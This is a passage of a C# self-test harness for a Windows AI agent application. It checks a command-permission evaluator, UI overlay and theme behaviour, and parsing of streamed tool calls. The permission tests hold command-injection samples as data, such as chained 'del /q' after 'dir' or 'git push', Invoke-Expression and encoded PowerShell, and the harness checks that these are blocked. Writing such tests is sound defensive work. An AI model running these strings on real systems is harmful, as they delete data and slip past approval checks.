                    bool psIex = PermissionEvaluator.IsReadOnlyCommand("powershell -Command \"Invoke-Expression (Get-Content x)\"");
                    bool psSubst = PermissionEvaluator.IsReadOnlyCommand("powershell -Command \"echo $(weird.exe)\"");
                    // 评审 P0 安全样本：cmd 语法注入形态必须全部落网
                    bool s1 = PermissionEvaluator.IsReadOnlyCommand("dir 'x & del /q D:\\data'");
                    bool s2 = PermissionEvaluator.IsReadOnlyCommand("dir ^\"x & del y^\"");
                    bool s3 = PermissionEvaluator.IsReadOnlyCommand("dir \u201Cx & del y\u201D");
                    bool s4 = PermissionEvaluator.IsReadOnlyCommand("tasklist /S \\\\remote /U dom\\u /P pw");
                    bool s5 = PermissionEvaluator.IsReadOnlyCommand("git branch -f main old-commit");
                    bool s6 = PermissionEvaluator.IsReadOnlyCommand("git push origin && del /q D:\\x");
                    bool s7 = PermissionEvaluator.IsReadOnlyCommand("dir \\\\server\\share");
                    var evalCfg = new WinAgent.Core.Configuration.AgentConfig { PermissionMode = "workspace-write" };
                    var roCfg = new WinAgent.Core.Configuration.AgentConfig { PermissionMode = "read-only" };
                    var runAttr = ToolDispatcher.GetAttribute("run_command");
                    // 决策级：workspace-write——只读 PS 放行（补层）、reg add Ask
                    var decRo = PermissionEvaluator.Evaluate("run_command", runAttr, evalCfg, out _, out var lblRo, null,
                        "{\"command\":\"powershell -NoProfile -Command \\\"Get-Process\\\"\"}");
                    var decAsk = PermissionEvaluator.Evaluate("run_command", runAttr, evalCfg, out _, out var lblW, null,
                        "{\"command\":\"reg add HKCU\\\\Software\\\\X /v k /d 1\"}");
                    // 决策级：cmd 原生只读族与 PS 只读管线均放行
                    var decPipe = PermissionEvaluator.Evaluate("run_command", runAttr, evalCfg, out _, out var lblPipe, null,
                        "{\"command\":\"powershell -NoProfile -Command \\\"Get-ChildItem | Where-Object {$_.Name -like '*.log'} | Select-Object Name\\\"\"}");
                    var decMix = PermissionEvaluator.Evaluate("run_command", runAttr, evalCfg, out var reasonMix, out var lblMix, null,
                        "{\"command\":\"git status; weirdtool.exe\"}");
                    var decWmic = PermissionEvaluator.Evaluate("run_command", runAttr, evalCfg, out _, out var lblWmic, null,
                        "{\"command\":\"wmic computersystem get Manufacturer,Model,SystemFamily /format:list & wmic systemenclosure get ChassisTypes/format:list\"}");
                    var decNatives = PermissionEvaluator.Evaluate("run_command", runAttr, evalCfg, out _, out var lblNat, null,
                        "{\"command\":\"git log --oneline -5 && tasklist | findstr /i \\\"cmd\\\"\"}");
                    // 决策级：read-only 模式——只读命令放行（行为变化 #11）、写命令拒绝
                    var decPlanRo = PermissionEvaluator.Evaluate("run_command", runAttr, roCfg, out _, out var lblPlanRo, null,
                        "{\"command\":\"git status\"}");
                    var decPlanW = PermissionEvaluator.Evaluate("run_command", runAttr, roCfg, out var reasonPlanW, out var lblPlanW, null,
                        "{\"command\":\"reg add HKCU\\\\X /v k /d 1\"}");
                    // 规则级：段级前缀规则——`git push:*` 放行 `git push origin`，
                    // 不得放行 `git push origin && del /q x`（非只读段 del 未命中）；
                    // 高危根命令旧首词通配（run_command:powershell）已失效；=精确 命中同命令。
                    var ruleCfg = new WinAgent.Core.Configuration.AgentConfig { PermissionMode = "workspace-write" };
                    ruleCfg.Permissions = new WinAgent.Core.Configuration.PermissionConfig
                    {
                        RememberPatterns = new System.Collections.Generic.List<string>
                        { "run_command:git push:*", "run_command:powershell", "run_command:=dir /b" }
                    };
                    bool rule1 = PermissionEvaluator.Evaluate("run_command", runAttr, ruleCfg, out _, out _, null,
                        "{\"command\":\"git push origin main\"}") == PermissionDecision.Allow;
                    bool rule2 = PermissionEvaluator.Evaluate("run_command", runAttr, ruleCfg, out _, out _, null,
                        "{\"command\":\"git push origin && del /q D:\\\\x\"}") != PermissionDecision.Allow;
                    bool rule3 = PermissionEvaluator.Evaluate("run_command", runAttr, ruleCfg, out _, out _, null,
                        "{\"command\":\"powershell -EncodedCommand AAAA\"}") != PermissionDecision.Allow;
                    bool rule4 = PermissionEvaluator.Evaluate("run_command", runAttr, ruleCfg, out _, out _, null,
                        "{\"command\":\"dir /b\"}") == PermissionDecision.Allow;
                    // 建议规则：git push → 段级前缀；powershell 写命令 → 整条精确（HighRiskRoot 不变）；
                    // npm run → 前缀；只读命令 → 空（不弹窗无需沉淀）
                    var sug1 = string.Join(";", WinAgent.Core.Tools.Permissions.RulePolicy.BuildSuggestedPatterns("run_command", "git push origin main"));
                    var sug2 = string.Join(";", WinAgent.Core.Tools.Permissions.RulePolicy.BuildSuggestedPatterns("run_command", "powershell -NoProfile -Command \"Set-Content -Path x -Value y\""));
                    var sug3 = string.Join(";", WinAgent.Core.Tools.Permissions.RulePolicy.BuildSuggestedPatterns("run_command", "npm run build"));
                    var sug4 = string.Join(";", WinAgent.Core.Tools.Permissions.RulePolicy.BuildSuggestedPatterns("run_command", "git status"));
                    bool evalOk = ro1 && !ro2 && !ro3 && ro4 && ro5 && ro6 && ro7 && ro8 && !ro9 && !ro10
                        && ro11 && !ro11b && !ro12 && !ro13 && !ro13b && ro14 && ro14b && !ro14c && !ro15
                        && ro16 && ro17 && !ro18 && ro19 && !ro20
                        && !psW && !psEnc && !psCall && !psIex && !psSubst
                        && !s1 && !s2 && !s3 && !s4 && !s5 && !s6 && !s7
                        && decRo == PermissionDecision.Allow && lblRo == "执行只读命令"
                        && decAsk == PermissionDecision.Ask && lblW == "执行写入命令"
                        && decPipe == PermissionDecision.Allow
                        && decWmic == PermissionDecision.Allow && lblWmic == "执行只读命令"
                        && decNatives == PermissionDecision.Allow && lblNat == "执行只读命令"
                        && decPlanRo == PermissionDecision.Allow && decPlanW == PermissionDecision.Deny
                        && decMix == PermissionDecision.Ask && reasonMix.Contains("未命中只读策略")
                        && rule1 && rule2 && rule3 && rule4
                        && sug1 == "run_command:git push:*"
                        && sug2 == "run_command:=powershell -NoProfile -Command \"Set-Content -Path x -Value y\""
                        && sug3 == "run_command:npm run build:*"
                        && sug4 == "";
                    // 工具卡参数摘要（2026-10-04 用户反馈：卡里看不到执行了什么命令）：
                    // run_command 提命令本体、路径类工具提路径，回退紧凑 JSON。
                    var dgCmd = WinAgent.ChatWpf.UI.ChatMessageView.FormatToolArgsDigest("run_command",
                        "{\"command\":\"git status\",\"timeoutSeconds\":60}");
                    var dgPath = WinAgent.ChatWpf.UI.ChatMessageView.FormatToolArgsDigest("read",
                        "{\"path\":\"D:\\\\work\\\\a.txt\"}");
                    var dgFall = WinAgent.ChatWpf.UI.ChatMessageView.FormatToolArgsDigest("grep",
                        "not-json");
                    // 标题口径：提取到主参数才拼（JSON 回退返回 null，不进折叠标题）
                    var dgTitle = WinAgent.ChatWpf.UI.ChatMessageView.FormatToolArgsDigest("run_command",
                        "{\"command\":\"git status\"}", false);
                    var dgTitleNull = WinAgent.ChatWpf.UI.ChatMessageView.FormatToolArgsDigest("todo_write",
                        "{\"items\":[{\"content\":\"a\"}]}", false);
                    bool dgOk = dgCmd == "git status" && dgPath == "D:\\work\\a.txt" && dgFall == "not-json"
                        && dgTitle == "git status" && dgTitleNull == null;
                    double Num(System.Text.RegularExpressions.Match m)
                        => m.Success && double.TryParse(m.Groups[1].Value,
                            System.Globalization.NumberStyles.Float,
                            System.Globalization.CultureInfo.InvariantCulture, out var v) ? v : -1;
                    bool pass = layout.Contains("layer=Visible") && layout.Contains("inputWrap=Hidden")
                        && layout.Contains("deny=visible") && layout.Contains("esc=clean")
                        && !layout.Contains("card=missing") && !layout.Contains("deny=missing")
                        && Num(System.Text.RegularExpressions.Regex.Match(layout, @" dW=([\d.]+)")) <= 1
                        && Num(System.Text.RegularExpressions.Regex.Match(layout, @" dx=([\d.]+)")) <= 2
                        && Num(System.Text.RegularExpressions.Regex.Match(layout, @" dy=([\d.]+)")) <= 2
                        && clsOk && evalOk && dgOk
                        && restored.Contains("layer=Collapsed") && restored.Contains("inputWrap=Visible")
                        && restored.Contains("card=missing");   // 收场后卡片宿主应已摘除
                    var report = new System.Text.StringBuilder();
                    report.AppendLine("AGG clsOk=" + clsOk + " evalOk=" + evalOk + " dgOk=" + dgOk);
                    report.AppendLine("layout  = " + layout);
                    report.AppendLine("dismiss = " + dismiss);
                    report.AppendLine("restored= " + restored);
                    report.AppendLine("cls readonly  = " + clsReadonly);
                    report.AppendLine("cls write     = " + clsWrite);
                    report.AppendLine("cls net       = " + clsNet);
                    report.AppendLine("cls both      = " + clsBoth);
                    report.AppendLine("cls danger    = " + clsDanger);
                    report.AppendLine("cls unknown   = " + clsUnknown);
                    report.AppendLine("ro  simple/unknown-seg/redirect/ps-wrap/script = "
                        + ro1 + "/" + ro2 + "/" + ro3 + "/" + ro4 + "/" + ro5);
                    report.AppendLine("ro  pipeline/regquery/version/startproc/callopr = "
                        + ro6 + "/" + ro7 + "/" + ro8 + "/" + ro9 + "/" + ro10);
                    report.AppendLine("ro  wmic/formaturl/&chain/cmdsubst/pct = "
                        + ro11 + "/" + ro11b + "/" + ro12 + "/" + ro13 + "/" + ro13b);
                    report.AppendLine("ro  merge/nulnull/devnull/callvar = "
                        + ro14 + "/" + ro14b + "/" + ro14c + "/" + ro15);
                    report.AppendLine("ro  pnp/wmipipe/qwinsta/quoteamp/startcmd = "
                        + ro16 + "/" + ro17 + "/" + ro18 + "/" + ro19 + "/" + ro20);
                    report.AppendLine("ps  write/encoded/callopr/iex/subst = " + psW + "/" + psEnc + "/" + psCall + "/" + psIex + "/" + psSubst);
                    report.AppendLine("sec quote-inj/caret/smartq/remote/gitf/chain/unc = "
                        + s1 + "/" + s2 + "/" + s3 + "/" + s4 + "/" + s5 + "/" + s6 + "/" + s7);
                    report.AppendLine("dec ps(ro layer) = " + decRo + " (" + lblRo + ")");
                    report.AppendLine("dec write     = " + decAsk + " (" + lblW + ")");
                    report.AppendLine("dec pspipe    = " + decPipe);
                    report.AppendLine("dec wmic      = " + decWmic + " (" + lblWmic + ")");
                    report.AppendLine("dec natives   = " + decNatives + " (" + lblNat + ")");
                    report.AppendLine("dec plan ro/w = " + decPlanRo + "/" + decPlanW);
                    report.AppendLine("dec mixed     = " + decMix + " reason=" + reasonMix);
                    report.AppendLine("rule pfx-allow/chain-block/rootdead/exact = " + rule1 + "/" + rule2 + "/" + rule3 + "/" + rule4);
                    report.AppendLine("sug gitpush/ps/npmrun/readonly = [" + sug1 + "] [" + sug2 + "] [" + sug3 + "] [" + sug4 + "]");
                    report.AppendLine("digest cmd/path/fallback = " + dgCmd + " / " + dgPath + " / " + dgFall);
                    report.AppendLine("digest title cmd/no-extract = " + dgTitle + " / " + (dgTitleNull == null ? "(null)" : dgTitleNull));
                    report.AppendLine("RESULT=" + (pass ? "PASS" : "FAIL"));
                    File.WriteAllText(outFile, report.ToString(), new System.Text.UTF8Encoding(true));
                    Console.WriteLine(report.ToString());
                    exit = pass ? 0 : 1;
                }
                catch (Exception ex)
                {
                    AppLogger.Error($"[permtest] FAIL {ex}");
                    try { File.WriteAllText(outFile, "exception: " + ex); } catch { }
                    exit = 2;
                }
                await Task.Delay(300);
                app.Dispatcher.InvokeShutdown();
            };
            app.Run(main);
            try { ConversationStore.Shutdown(); } catch { }
            AppLogger.Info($"[permtest] exit {exit}");
            Environment.Exit(exit);
        }

        /// <summary>--masktest：设置遮罩显/隐卡顿修复自检（开真实主窗，不调 LLM）。</summary>
        private static void RunMaskTest(string outFile)
        {
            InitCommon();
            var app = new System.Windows.Application { ShutdownMode = System.Windows.ShutdownMode.OnExplicitShutdown };
            app.DispatcherUnhandledException += (s, e) =>
            {
                AppLogger.Error($"[masktest] UI exception: {e.Exception}");
                try { File.WriteAllText(outFile, "ui exception: " + e.Exception); } catch { }
                e.Handled = false;
            };
            MainWindow main;
            try
            {
                main = new MainWindow(Config);
            }
            catch (Exception ex)
            {
                AppLogger.Error($"[masktest] 构造失败 {ex}");
                try { File.WriteAllText(outFile, "ctor exception: " + ex); } catch { }
                try { ConversationStore.Shutdown(); } catch { }
                Environment.Exit(2);
                return;
            }
            int exit = 2;
            main.Loaded += async (s, e) =>
            {
                try
                {
                    await Task.Delay(1200);   // 主窗布局/侧栏就绪
                    double chatHBase = main.GuiTestChatListHeight();
                    int applyBase = main.GuiTestThemeApplyCount;

                    // A. 遮罩显示：输入区 Hidden 占位保留、聊天区不扩跳、主题零重刷
                    main.GuiTestMaskShow();
                    await Task.Delay(400);   // 布局传递
                    string show = main.GuiTestMaskRead();
                    double dChat = Math.Abs(main.GuiTestChatListHeight() - chatHBase);

                    // B. 遮罩收起：恢复输入区
                    main.GuiTestMaskHide();
                    await Task.Delay(400);
                    string hide = main.GuiTestMaskRead();

                    // C. 设置窗开关链（未改任何配置）：Closed 返回即遮罩收起；排版稳定后 ApplyTheme 仍零执行
                    main.GuiTestOpenSettings();
                    await Task.Delay(1000);   // 设置窗构建 + 首帧
                    main.GuiTestCloseSettings();
                    string closedNow = main.GuiTestMaskRead();   // Closed 同步返回即读
                    await Task.Delay(800);   // 放行 Background 优先级的排队刷新（若有）
                    string settled = main.GuiTestMaskRead();
                    int applyDelta = main.GuiTestThemeApplyCount - applyBase;

                    double Num(System.Text.RegularExpressions.Match m)
                        => m.Success && double.TryParse(m.Groups[1].Value,
                            System.Globalization.NumberStyles.Float,
                            System.Globalization.CultureInfo.InvariantCulture, out var v) ? v : -1;
                    System.Text.RegularExpressions.Regex rxInputWrapH = new System.Text.RegularExpressions.Regex(@"inputWrapH=([\d.]+)");
                    System.Text.RegularExpressions.Regex rxChatH = new System.Text.RegularExpressions.Regex(@"chatH=([\d.]+)");
                    bool aOk = show.Contains("mask=Visible") && show.Contains("inputWrap=Hidden")
                        && Num(rxInputWrapH.Match(show)) > 0          // Hidden 保留占位（Collapsed 则为 0）
                        && dChat <= 0.5                               // 聊天区不扩跳
                        && main.GuiTestThemeApplyCount == applyBase;  // 显示遮罩本身不触发主题重刷
                    bool bOk = hide.Contains("mask=Collapsed") && hide.Contains("inputWrap=Visible");
                    // 无遮罩定稿（2026-10-12）：开/关设置窗全程不挂遮罩、输入区不隐藏
                    bool cOk = closedNow.Contains("mask=Collapsed") && closedNow.Contains("inputWrap=Visible")
                        && settled.Contains("mask=Collapsed") && settled.Contains("inputWrap=Visible")
                        && applyDelta == 0;                           // 未改配置：ApplyTheme 零执行（旧代码此处 ≥1）
                    bool pass = aOk && bOk && cOk;
                    var report = new System.Text.StringBuilder();
                    report.AppendLine("AGG show=" + aOk + " hide=" + bOk + " closedChain=" + cOk);
                    report.AppendLine("show    = " + show + " dChat=" + Math.Round(dChat, 2));
                    report.AppendLine("hide    = " + hide);
                    report.AppendLine("closedNow  = " + closedNow);
                    report.AppendLine("settled    = " + settled);
                    report.AppendLine("applyDelta = " + applyDelta + " (expect 0)");
                    report.AppendLine("RESULT=" + (pass ? "PASS" : "FAIL"));
                    File.WriteAllText(outFile, report.ToString(), new System.Text.UTF8Encoding(true));
                    Console.WriteLine(report.ToString());
                    exit = pass ? 0 : 1;
                }
                catch (Exception ex)
                {
                    AppLogger.Error($"[masktest] FAIL {ex}");
                    try { File.WriteAllText(outFile, "exception: " + ex); } catch { }
                    exit = 2;
                }
                await Task.Delay(300);
                app.Dispatcher.InvokeShutdown();
            };
            app.Run(main);
            try { ConversationStore.Shutdown(); } catch { }
            AppLogger.Info($"[masktest] exit {exit}");
            Environment.Exit(exit);
        }

        /// <summary>--cornerprobe：输入卡四角换肤残留取证。暗黑预设起窗 → 走设置窗同款切换链
        /// （ApplyTo + Save → Saved → QueueApplyTheme）切明亮 → 采样对比；结束后恢复原配置。</summary>
        private static void RunCornerProbe(string outFile)
        {
            InitCommon();
            // 原配置快照（探针会整体套预设，结束必须原样恢复）
            string originalJson = null;
            try { originalJson = System.Text.Json.JsonSerializer.Serialize(Config.Agent); } catch { }

            // 暗黑起窗：构造前套暗黑预设并落盘（Saved 此时无主窗订阅者，安全）
            WinAgent.UI.Wpf.SettingsViewModel.AppearancePresets[1].ApplyTo(Config.Agent);
            WinAgent.Configuration.ConfigStore.Save(Config.Agent);

            var app = new System.Windows.Application { ShutdownMode = System.Windows.ShutdownMode.OnExplicitShutdown };
            app.DispatcherUnhandledException += (s, e) =>
            {
                AppLogger.Error($"[cornerprobe] UI exception: {e.Exception}");
                try { File.WriteAllText(outFile, "ui exception: " + e.Exception); } catch { }
                e.Handled = false;
            };
            MainWindow main;
            try
            {
                main = new MainWindow(Config);
            }
            catch (Exception ex)
            {
                AppLogger.Error($"[cornerprobe] 构造失败 {ex}");
                try { File.WriteAllText(outFile, "ctor exception: " + ex); } catch { }
                try { ConversationStore.Shutdown(); } catch { }
                Environment.Exit(2);
                return;
            }
            int exit = 2;
            main.Loaded += async (s, e) =>
            {
                try
                {
                    await Task.Delay(1500);   // 布局/输入卡首帧就绪
                    string dark = main.GuiTestCornerSample("dark ");

                    // 与设置窗「显示模式」同一条切换链：ApplyTo → Save → Saved → QueueApplyTheme
                    WinAgent.UI.Wpf.SettingsViewModel.AppearancePresets[0].ApplyTo(Config.Agent);
                    WinAgent.Configuration.ConfigStore.Save(Config.Agent);
                    await Task.Delay(2500);   // Background 优先级 ApplyTheme + 全链重绘
                    string light = main.GuiTestCornerSample("light");

                    var report = new System.Text.StringBuilder();
                    report.AppendLine(dark);
                    report.AppendLine(light);
                    // 断言：两阶段四角都与 paneBg 同色（切明亮后仍残留 #171717 即 FAIL）
                    bool pass = dark.Contains("cornersOk=True") && light.Contains("cornersOk=True");
                    report.AppendLine("RESULT=" + (pass ? "PASS" : "FAIL"));
                    File.WriteAllText(outFile, report.ToString(), new System.Text.UTF8Encoding(true));
                    Console.WriteLine(report.ToString());
                    exit = pass ? 0 : 1;
                }
                catch (Exception ex)
                {
                    AppLogger.Error($"[cornerprobe] FAIL {ex}");
                    try { File.WriteAllText(outFile, "exception: " + ex); } catch { }
                    exit = 2;
                }
                // 恢复原配置（无论成败；恢复会再触发一次 ApplyTheme，等其收尾）
                try
                {
                    if (originalJson != null)
                    {
                        Config.Agent = System.Text.Json.JsonSerializer.Deserialize<WinAgent.Core.Configuration.AgentConfig>(originalJson);
                        WinAgent.Configuration.ConfigStore.Save(Config.Agent);
                    }
                }
                catch (Exception ex) { AppLogger.Warn($"[cornerprobe] 配置恢复失败: {ex.Message}"); }
                await Task.Delay(800);
                app.Dispatcher.InvokeShutdown();
            };
            app.Run(main);
            try { ConversationStore.Shutdown(); } catch { }
            AppLogger.Info($"[cornerprobe] exit {exit}");
            Environment.Exit(exit);
        }

        /// <summary>--snap：进程内自绘整窗 PNG（TEMP-DEBUG 遮挡排查——无桌面会话的截图替代）。</summary>
        private static void RunSnap(string outFile, string titleMatch, string scrollMode, double scrollUp)
        {
            InitCommon();
            var app = new System.Windows.Application { ShutdownMode = System.Windows.ShutdownMode.OnExplicitShutdown };
            var main = new MainWindow(Config);
            main.Loaded += async (s, e) =>
            {
                bool loaded = false;
                try
                {
                    await Task.Delay(1200);   // 侧栏/主题就绪
                    loaded = main.GuiTestLoadByTitle(titleMatch);
                    await Task.Delay(2500);   // 回放+滚动就绪
                    if (scrollMode == "trace")
                    {
                        // 轨迹页签核对模式（2026-10-01）：切页签 → 驱动一次真实跳转（选中最后一步，
                        // 走 SelectionChanged → JumpTo 新路径）→ 截图核对虚拟化右栏渲染与定位。
                        main.GuiTestShowTrace();
                        await Task.Delay(1500);
                        main.GuiTestJumpLastTraceStep();
                        await Task.Delay(1200);
                    }
                    else if (scrollMode == "sqlpane" || scrollMode == "sqlpane-onlyright")
                    {
                        // 右栏页签目检模式（2026-10-30）：等插件注册后开 SQL 页签，核对页签行
                        // 已并入主标题行、右栏卡片内容顶满（无卡片内页签行）。
                        for (int i = 0; i < 20; i++)
                        {
                            if (main.GuiTestOpenSqlSideTab() != null) break;
                            await Task.Delay(500);
                        }
                        await Task.Delay(1000);
                        if (scrollMode == "sqlpane-onlyright") main.GuiTestApplyLayoutMode(false, false, true);
                        await Task.Delay(800);
                    }
                    else if (scrollMode != null) main.GuiTestScrollChat(scrollMode, scrollUp);
                    await Task.Delay(900);    // 滚动稳定
                    var w = Math.Max(1, (int)main.ActualWidth);
                    var h = Math.Max(1, (int)main.ActualHeight);
                    var rtb = new System.Windows.Media.Imaging.RenderTargetBitmap(w, h, 96, 96, System.Windows.Media.PixelFormats.Pbgra32);
                    rtb.Render(main);
                    var enc = new System.Windows.Media.Imaging.PngBitmapEncoder();
                    enc.Frames.Add(System.Windows.Media.Imaging.BitmapFrame.Create(rtb));
                    using (var fs = System.IO.File.Create(outFile)) enc.Save(fs);
                    AppLogger.Info($"[snap] loaded={loaded} scroll={scrollMode ?? "bottom"}/{scrollUp} {w}x{h} -> {outFile}");
                }
                catch (Exception ex) { AppLogger.Error($"[snap] FAIL {ex}"); }
                await Task.Delay(400);
                app.Dispatcher.InvokeShutdown();
            };
            app.Run(main);
            try { ConversationStore.Shutdown(); } catch { }
            Environment.Exit(0);
        }

        /// <summary>--selftest 主体（2026-10-06 客户机三缺陷修复的常备回归门，RunDiffTest 同款骨架）。
        /// 覆盖：T1 重复键 JsonObject 三态（修复前该场景直接整轮崩溃）/ T2 ToArgumentsDict 容错面 /
        /// T3 todo 控制字符清洗 / T4 OpenAI-SSE 重复键注入回放 / T5 HarnessConfig 死路径会话内剔除 /
        /// T7 Anthropic-SSE 同构回放 / T8 参数字典 → JsonObject 回灌 round-trip。
        /// 报告 UTF-8 带 BOM，RESULT=PASS/FAIL，exit 0/1。</summary>
        private static void RunSelfTest(string outFile)
        {
            var report = new System.Text.StringBuilder();
            int failures = 0;
            Action<bool, string, string> check = (cond, name, detail) =>
            {
                if (cond) report.AppendLine("PASS " + name + (detail != null ? "  " + detail : ""));
                else { failures++; report.AppendLine("FAIL " + name + (detail != null ? "  " + detail : "")); }
            };

            try
            {
                InitCommon();
                var mapper = typeof(WinAgent.Core.Llm.PiAi.PiAiMapper);

                // ---- T1：JsonObject 重复键三态（修复 1 的分水岭；预验已在分发程序集实测通过）----
                var dupNode = JsonNode.Parse("{\"content\":\"a\",\"content\":\"b\"}") as JsonObject;
                check(dupNode != null, "t1.dup-parse-ok", "JsonNode.Parse 对重复键应解析成功（惰性字典不物化）");

                string dupJson = null;
                bool toJsonThrew = false;
                try { dupJson = dupNode.ToJsonString(); } catch { toJsonThrew = true; }
                var contentCount = dupJson == null ? 0 :
                    (dupJson.Length - dupJson.Replace("content", "").Length) / "content".Length;
                check(!toJsonThrew && contentCount == 2, "t1.tojson-no-throw",
                    $"双键保留 content×{contentCount}: {dupJson}");

                bool countThrew = false;
                string countExType = null;
                try { var _ = dupNode.Count; }
                catch (Exception ex) { countThrew = true; countExType = ex.GetType().Name; }
                check(countThrew && countExType == nameof(ArgumentException), "t1.count-throws-argex",
                    countThrew ? countExType : "(未抛——STJ 行为已变，修复 1 注释需更新)");

                var dict1 = WinAgent.Core.Llm.PiAi.PiAiMapper.ToArgumentsDict(dupNode);
                object lv1 = null;
                check(dict1 != null && dict1.TryGetValue("content", out lv1)
                    && (lv1 as string) == "b", "t1.toarguments-last-wins", lv1 as string);

                // ---- T2：ToArgumentsDict / ParseArgumentsToDict 容错面 ----
                var dictNull = WinAgent.Core.Llm.PiAi.PiAiMapper.ToArgumentsDict(null);
                check(dictNull != null && dictNull.Count == 0, "t2.null-empty", null);
                var dictEmpty = WinAgent.Core.Llm.PiAi.PiAiMapper.ToArgumentsDict(new JsonObject());
                check(dictEmpty.Count == 0, "t2.empty-object", null);

                var nested = JsonNode.Parse("{\"a\":{\"x\":1,\"x\":2},\"content\":\"z\"}") as JsonObject;
                var dictN = WinAgent.Core.Llm.PiAi.PiAiMapper.ToArgumentsDict(nested);
                var nestedA = dictN.TryGetValue("a", out var na) ? na as Dictionary<string, object?> : null;
                object nx = null;
                check(dictN.TryGetValue("content", out var nz) && (nz as string) == "z"
                    && nestedA != null && nestedA.TryGetValue("x", out nx) && Convert.ToInt64(nx) == 2,
                    "t2.nested-dup-last-wins", nestedA == null ? "a 缺失" : "x=" + nx);

                var dictBad = WinAgent.Core.Llm.MeaiMapper.ParseArgumentsToDict("{\"broken");
                check(dictBad != null && dictBad.Count == 0, "t2.invalid-json-empty", null);

                var longObj = new JsonObject { ["content"] = new string('x', 50_000) };
                var dictLong = WinAgent.Core.Llm.PiAi.PiAiMapper.ToArgumentsDict(longObj);
                check(dictLong.TryGetValue("content", out var lc) && (lc as string)?.Length == 50_000,
                    "t2.long-string-preserved", ((lc as string)?.Length ?? -1) + " chars");

                // ---- T3：todo 控制字符清洗（2026-10-06 现场 \r 污染落库）----
                check(TodoTools.SanitizeTodoText("a\r\nb") == "a\nb", "t3.crlf-to-lf", null);
                check(TodoTools.SanitizeTodoText("x\u0003y") == "xy", "t3.strip-ctrl", null);
                check(TodoTools.SanitizeTodoText("终止\r A\r 类") == "终止 A 类", "t3.field-case-replay", null);
                check(TodoTools.SanitizeTodoText("clean\ttext\nline") == "clean\ttext\nline", "t3.keep-nl-tab", null);
                check(TodoTools.SanitizeTodoText("") == "", "t3.empty-pass-through", null);

                var todosJson = "["
                    + "{\"content\":\"终止\\r A\\r 类\",\"status\":\"completed\"},"
                    + "{\"content\":\"行2\\r\\n行3\",\"status\":\"bad-status\"},"
                    + "{\"content\":\"" + new string('x', 250) + "\",\"status\":\"pending\"}"
                    + "]";
                var r3 = TodoTools.WriteTodos(todosJson);
                int t3Total = -1, t3Completed = -1;
                try
                {
                    using var d3 = JsonDocument.Parse(r3);
                    t3Total = d3.RootElement.GetProperty("total").GetInt32();
                    t3Completed = d3.RootElement.GetProperty("completed").GetInt32();
                }
                catch { }
                check(t3Total == 3 && t3Completed == 1, "t3.writetodos-ok",
                    $"total={t3Total} completed={t3Completed}");

                var itemsJson = TodoTools.CurrentItemsJson(0);
                var hasCtrl = itemsJson != null && itemsJson.Any(ch => ch < ' ' && ch != '\n' && ch != '\t');
                string item0 = null, item1 = null; int item2Len = -1;
                try
                {
                    using var d3i = JsonDocument.Parse(itemsJson);
                    item0 = d3i.RootElement[0].GetProperty("content").GetString();
                    item1 = d3i.RootElement[1].GetProperty("content").GetString();
                    item2Len = d3i.RootElement[2].GetProperty("content").GetString().Length;
                }
                catch { }
                check(!hasCtrl && item0 == "终止 A 类" && item1 == "行2\n行3" && item2Len == 200,
                    "t3.sanitized-persisted", $"item0=[{item0}] item2Len={item2Len}");

                var many = new System.Text.StringBuilder("[");
                for (int i = 0; i < 101; i++)
                {
                    if (i > 0) many.Append(',');
                    many.Append("{\"content\":\"项").Append(i).Append("\",\"status\":\"pending\"}");
                }
                many.Append(']');
                var rMany = TodoTools.WriteTodos(many.ToString());
                var manyTotal = -1;
                try { using var dm = JsonDocument.Parse(rMany); manyTotal = dm.RootElement.GetProperty("total").GetInt32(); } catch { }
                check(manyTotal == 100, "t3.cap-100", "total=" + manyTotal);

                var rNa = TodoTools.WriteTodos("{}");
                check(rNa != null && rNa.Contains("error"), "t3.non-array-error", null);
                TodoTools.ResetForSession(0);

                // ---- T4：OpenAI-SSE 重复键参数注入回放（修复前 ToArgumentsDict.Count 直接炸整轮）----
                var sseOpenAi = string.Join("",
                    "data: " + MakeOpenAiToolDelta("call_t4", "memory_write", "{\"content\":\"first\",") + "\n\n",
                    "data: " + MakeOpenAiToolDelta(null, null, "\"content\":\"second\"}") + "\n\n",
                    "data: {\"choices\":[{\"delta\":{},\"finish_reason\":\"tool_calls\"}]}\n\n",
                    "data: [DONE]\n\n");
                var fc4 = ReplayToolCallSse("openai-compatible", "http://127.0.0.1:1/v1", sseOpenAi);
                check(fc4.Count == 1 && fc4[0].CallId == "call_t4" && fc4[0].Name == "memory_write",
                    "t4.toolcall-intact", fc4.Count == 1 ? fc4[0].Name : "count=" + fc4.Count);
                object c4 = null;
                check(fc4.Count == 1 && fc4[0].Arguments != null
                    && fc4[0].Arguments.TryGetValue("content", out c4) && (c4 as string) == "second",
                    "t4.dup-key-last-wins", c4 as string);

                // ---- T7：Anthropic-SSE 同构回放（仓库默认模型即 anthropic 协议，2026-10-06 现场大概率同路径）----
                var sseAnthropic = string.Join("",
                    MakeAnthropicSse("message_start", new JsonObject
                    {
                        ["type"] = "message_start",
                        ["message"] = new JsonObject { ["id"] = "msg_t7", ["model"] = "t7-model",
                            ["usage"] = new JsonObject { ["input_tokens"] = 1, ["output_tokens"] = 1 } },
                    }),
                    MakeAnthropicSse("content_block_start", new JsonObject
                    {
                        ["type"] = "content_block_start", ["index"] = 0,
                        ["content_block"] = new JsonObject { ["type"] = "tool_use", ["id"] = "toolu_t7",
                            ["name"] = "memory_write", ["input"] = new JsonObject() },
                    }),
                    MakeAnthropicSse("content_block_delta", new JsonObject
                    {
                        ["type"] = "content_block_delta", ["index"] = 0,
                        ["delta"] = new JsonObject { ["type"] = "input_json_delta", ["partial_json"] = "{\"content\":\"a\"," },
                    }),
                    MakeAnthropicSse("content_block_delta", new JsonObject
                    {
                        ["type"] = "content_block_delta", ["index"] = 0,
                        ["delta"] = new JsonObject { ["type"] = "input_json_delta", ["partial_json"] = "\"content\":\"b\"}" },
                    }),
                    MakeAnthropicSse("content_block_stop", new JsonObject { ["type"] = "content_block_stop", ["index"] = 0 }),
                    MakeAnthropicSse("message_delta", new JsonObject
                    {
                        ["type"] = "message_delta", ["delta"] = new JsonObject { ["stop_reason"] = "tool_use" },
                    }),
                    MakeAnthropicSse("message_stop", new JsonObject { ["type"] = "message_stop" }));
                var fc7 = ReplayToolCallSse("anthropic", "http://127.0.0.1:1/anthropic", sseAnthropic);
                check(fc7.Count == 1 && fc7[0].CallId == "toolu_t7" && fc7[0].Name == "memory_write",
                    "t7.toolcall-intact", fc7.Count == 1 ? fc7[0].Name : "count=" + fc7.Count);
                object c7 = null;
                check(fc7.Count == 1 && fc7[0].Arguments != null
